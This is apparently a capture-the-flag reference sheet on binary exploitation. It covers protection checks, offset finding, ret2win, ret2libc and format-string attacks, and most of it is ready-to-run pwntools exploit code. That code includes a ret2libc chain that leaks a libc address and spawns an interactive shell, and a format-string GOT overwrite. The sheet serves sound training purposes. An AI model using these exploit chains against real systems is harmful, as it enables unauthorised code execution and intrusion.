---
title: Pwn basics: overflow, ret2win, ret2libc, format strings
category: pwn
tags: pwn binary exploitation buffer overflow stack ret2win ret2libc rop gadgets ropgadget one_gadget pwntools cyclic checksec nx pie canary aslr format string %p %n printf leak got plt puts libc database libc.rip gets scanf
sources: https://docs.pwntools.com/en/stable/, https://github.com/Gallopsled/pwntools-tutorial, https://ir0nstone.gitbook.io/notes/binexp/stack, https://book.hacktricks.wiki/en/binary-exploitation/index.html, https://github.com/david942j/one_gadget, https://libc.rip/
author: researcher
---

# Pwn basics

## Read the protections first
```bash
checksec --file=./vuln      # NX, PIE, Canary, RELRO
```
- No canary + `gets`/`scanf("%s")`/`read` bigger than buffer → stack overflow.
- NX off → shellcode on the stack. NX on → ROP / ret2win / ret2libc.
- PIE on → need a leak of a code address first. Full RELRO → no GOT overwrite.

## Find the offset to the return address
```python
from pwn import *
p = process('./vuln'); p.sendline(cyclic(200)); p.wait()
core = p.corefile; print(cyclic_find(core.read(core.rsp, 4)))   # 64-bit; use core.eip for 32-bit
```
Or in gdb: `run <<< $(python3 -c "from pwn import *;print(cyclic(200).decode())")`, then `cyclic -l <value in RIP/RSP>`.

## ret2win (a function that prints the flag exists)
```python
from pwn import *
elf = context.binary = ELF('./vuln')
io = remote('host', 1337)          # or process()
ret = ROP(elf).find_gadget(['ret'])[0]          # stack alignment for movaps on 64-bit
io.sendline(b'A'*OFFSET + p64(ret) + p64(elf.sym.win))
io.interactive()
```
**Pitfalls:** crash inside `system`/`printf` on 64-bit = misaligned stack → add one `ret` gadget.

## ret2libc (leak, then system("/bin/sh"))
```python
rop = ROP(elf)
rop.puts(elf.got.puts); rop.call(elf.sym.main)
io.sendline(b'A'*OFFSET + rop.chain())
leak = u64(io.recvline().strip().ljust(8, b'\0'))
libc = ELF('./libc.so.6'); libc.address = leak - libc.sym.puts
rop2 = ROP(libc); rop2.raw(rop2.find_gadget(['ret'])[0]); rop2.system(next(libc.search(b'/bin/sh\0')))
io.sendline(b'A'*OFFSET + rop2.chain()); io.interactive()
```
No libc given? Look up the leaked offset's last 3 hex digits on libc.rip. `one_gadget libc.so.6` gives single-address shells.

## Format strings
**When you see:** `printf(buf)` with your input.
```bash
for i in $(seq 1 40); do echo "%$i\$p" | ./vuln; done     # find your input's position and stack leaks (canary, PIE, libc)
```
```python
payload = fmtstr_payload(OFFSET, {elf.got.exit: elf.sym.win})   # write with %n
```
`%s` at the right index reads strings (e.g. a flag already on the stack: `%7$s`).

## Template
```python
from pwn import *
elf = context.binary = ELF('./vuln', checksec=False)
def start(): return remote(args.HOST, int(args.PORT)) if args.REMOTE else process(elf.path)
io = start()
# io.recvuntil(b'> '); io.sendline(payload)
io.interactive()
```
Run `python3 x.py REMOTE HOST=1.2.3.4 PORT=1337`. The hub's Pwn page generates this from a challenge's `nc` line.
